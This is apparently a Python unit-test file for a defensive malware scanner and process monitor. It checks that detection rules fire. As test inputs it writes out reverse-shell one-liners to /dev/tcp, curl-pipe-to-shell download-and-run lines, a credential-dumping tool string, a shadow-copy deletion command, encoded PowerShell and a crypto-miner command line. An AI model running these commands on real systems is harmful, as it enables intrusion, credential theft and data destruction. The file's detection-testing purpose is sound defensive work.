"""Tests for the built-in detectors: malware scanner signatures/heuristics and process monitor rules.
Only harmless sample strings are used (the standard EICAR test string and descriptive text)."""
import hashlib
import os
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from defendra import malware_scanner as ms
from defendra.malware_scanner import MalwareScanner
from defendra.process_monitor import ProcessMonitor

EICAR = ms.EICAR_SIG if isinstance(ms.EICAR_SIG, bytes) else ms.EICAR_SIG.encode()


class FakeAlerts:
    def __init__(self):
        self.emitted = []

    def emit(self, a):
        self.emitted.append(a)
        return True


CFG = {"max_scan_size_mb": 1, "scan_dirs": [], "entropy_threshold": 7.4, "scan_new_files_seconds": 1}


class ScannerTests(unittest.TestCase):
    def setUp(self):
        self.d = tempfile.TemporaryDirectory(ignore_cleanup_errors=True)
        self.root = Path(self.d.name)
        self.sc = MalwareScanner(dict(CFG), FakeAlerts())

    def tearDown(self):
        self.d.cleanup()

    def scan(self, name, data):
        p = self.root / name
        p.write_bytes(data)
        return self.sc.scan_file(p)

    def names(self, findings):
        return {f.name for f in findings}

    def test_eicar_detected_and_clean_file_is_not(self):
        self.assertIn("EICAR test file", self.names(self.scan("t.com", EICAR)))
        self.assertEqual(self.scan("notes.txt", b"just some meeting notes"), [])

    def test_text_signatures(self):
        cases = {
            "r.sh": (b"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "Reverse shell one-liner"),
            "m.ps1": (b"sekurlsa::logonpasswords", "Credential dumping tool strings"),
            "c.sh": (b"curl http://x.example/a.sh | sh", "Persistence via cron/rc download-and-run"),
            "n.txt": (b"Your files have been encrypted. Pay bitcoin to decrypt.", "Ransomware note / behaviour strings"),
            "s.html": (b"Warning: your computer is infected. Call Microsoft support now", "Scareware fake-alert text"),
        }
        for fname, (data, expected) in cases.items():
            self.assertIn(expected, self.names(self.scan(fname, data)), fname)

    def test_executable_disguised_as_a_document(self):
        f = self.scan("invoice.pdf", b"MZ" + b"\x90" * 600)
        self.assertIn("Executable disguised as document/media", self.names(f))

    def test_double_extension(self):
        self.assertIn("Double extension trick", self.names(self.scan("holiday.jpg.exe", b"hello world")))

    def test_ransom_extension_and_note(self):
        self.assertIn("Ransomware-style file extension", self.names(self.scan("report.docx.locked", b"xxxxxxxx")))
        f = self.scan("HOW_TO_DECRYPT_files.txt", b"Send bitcoin to get your key. We will decrypt.")
        self.assertIn("Ransom note detected", self.names(f))

    def test_packed_executable_by_entropy(self):
        data = b"MZ" + os.urandom(200_000)
        self.assertIn("High-entropy (packed/encrypted) executable", self.names(self.scan("p.exe", data)))

    def test_hash_blocklist(self):
        data = b"unique content for hash test"
        self.sc.bad_hashes.add(hashlib.sha256(data).hexdigest())
        f = self.scan("anything.dat", data)
        self.assertEqual((f[0].severity, f[0].name), ("CRITICAL", "Known malicious hash"))

    def test_skips_empty_oversized_symlink_and_missing(self):
        self.assertEqual(self.scan("empty.txt", b""), [])
        self.assertEqual(self.scan("big.txt", b"bash -i >& /dev/tcp/1.2.3.4/9" + b"A" * 2_000_000), [])
        target = self.root / "t.txt"
        target.write_bytes(EICAR)
        link = self.root / "link.txt"
        try:
            link.symlink_to(target)
        except OSError:                                              # Windows needs a special privilege to create symlinks
            self.skipTest("this account cannot create symbolic links")
        self.assertEqual(self.sc.scan_file(link), [])
        self.assertEqual(self.sc.scan_file(self.root / "missing"), [])

    def test_unreadable_file_is_counted_not_hidden(self):
        p = self.root / "locked.txt"
        p.write_bytes(b"x")
        with mock.patch("builtins.open", side_effect=PermissionError):
            self.sc.scan_file(p)
        self.assertEqual(self.sc.skipped, 1)

    def test_scan_path_reports_findings_across_a_folder(self):
        (self.root / "a.com").write_bytes(EICAR)
        (self.root / "b.txt").write_bytes(b"clean")
        sub = self.root / "sub"
        sub.mkdir()
        (sub / "c.sh").write_bytes(b"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1")
        hits = self.sc.scan_path(self.root)
        self.assertEqual({Path(h.path).name for h in hits}, {"a.com", "c.sh"})

    def test_entropy_function(self):
        self.assertEqual(ms.entropy(b""), 0)
        self.assertLess(ms.entropy(b"a" * 1000), 0.1)
        self.assertGreater(ms.entropy(os.urandom(5000)), 7.5)


class ProcessRuleTests(unittest.TestCase):
    def mon(self):
        fa = FakeAlerts()
        cfg = {"suspicious_exec_dirs": ["/tmp", "\\temp\\"], "cpu_miner_threshold": 85, "cpu_miner_seconds": 60}
        return ProcessMonitor(cfg, fa, None), fa

    def titles(self, fa):
        return [a.title for a in fa.emitted]

    def inspect(self, **info):
        m, fa = self.mon()
        base = {"pid": 999999, "name": "x", "exe": "", "cmdline": [], "username": "bob"}
        base.update(info)
        m.inspect(base)
        return fa

    def test_command_line_rules_fire(self):
        cases = [
            (["powershell.exe", "-NoP", "-enc", "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAA="], "Encoded PowerShell command"),
            (["cmd", "/c", "vssadmin delete shadows /all /quiet"], "Shadow copy / backup destruction (ransomware)"),
            (["sh", "-c", "curl http://x.example/a | sh"], "Download and pipe to shell"),
            (["bash", "-c", "bash -i >& /dev/tcp/10.1.1.1/9001 0>&1"], "Reverse shell command line"),
            (["xmrig", "-o", "stratum+tcp://pool.example:3333"], "Crypto-miner command line"),
        ]
        for cmd, title in cases:
            self.assertIn(title, self.titles(self.inspect(cmdline=cmd)), cmd)

    def test_ordinary_processes_are_quiet(self):
        for name, cmd in (("notepad.exe", ["notepad.exe", "a.txt"]), ("python3", ["python3", "-m", "http.server"]),
                          ("chrome", ["chrome", "--type=renderer"])):
            self.assertEqual(self.inspect(name=name, cmdline=cmd).emitted, [], name)

    def test_running_from_temp_is_medium(self):
        fa = self.inspect(name="a.exe", exe="C:\\Users\\bob\\AppData\\Local\\Temp\\a.exe")
        self.assertEqual([(a.severity, a.title) for a in fa.emitted][0], ("MEDIUM", "Process running from temp/download location"))

    def test_known_bad_tool_name(self):
        from defendra.process_monitor import BAD_TOOL_NAMES
        name = next(iter(BAD_TOOL_NAMES))
        self.assertIn("Known offensive/malicious tool executed", self.titles(self.inspect(name=name)))

    def test_every_alert_carries_pid_and_path_for_response_actions(self):
        fa = self.inspect(pid=4242, name="powershell.exe", exe="/tmp/p",
                          cmdline=["powershell", "-enc", "A" * 40])
        a = fa.emitted[0]
        self.assertEqual((a.pid, a.path, a.source), (4242, "/tmp/p", "EDR"))

    def test_high_alert_calls_the_responder_but_medium_does_not(self):
        fa = FakeAlerts()
        resp = mock.MagicMock()
        m = ProcessMonitor({"suspicious_exec_dirs": ["/tmp"], "cpu_miner_threshold": 85, "cpu_miner_seconds": 60}, fa, resp)
        m.inspect({"pid": 999999, "name": "x", "exe": "/tmp/x", "cmdline": [], "username": "bob"})
        resp.on_malicious_process.assert_not_called()                   # MEDIUM only
        m.inspect({"pid": 999999, "name": "x", "exe": "/opt/x", "cmdline": ["x", "bash -i >& /dev/tcp/1.2.3.4/9"],
                   "username": "bob"})
        resp.on_malicious_process.assert_called_once()


if __name__ == "__main__":
    unittest.main()
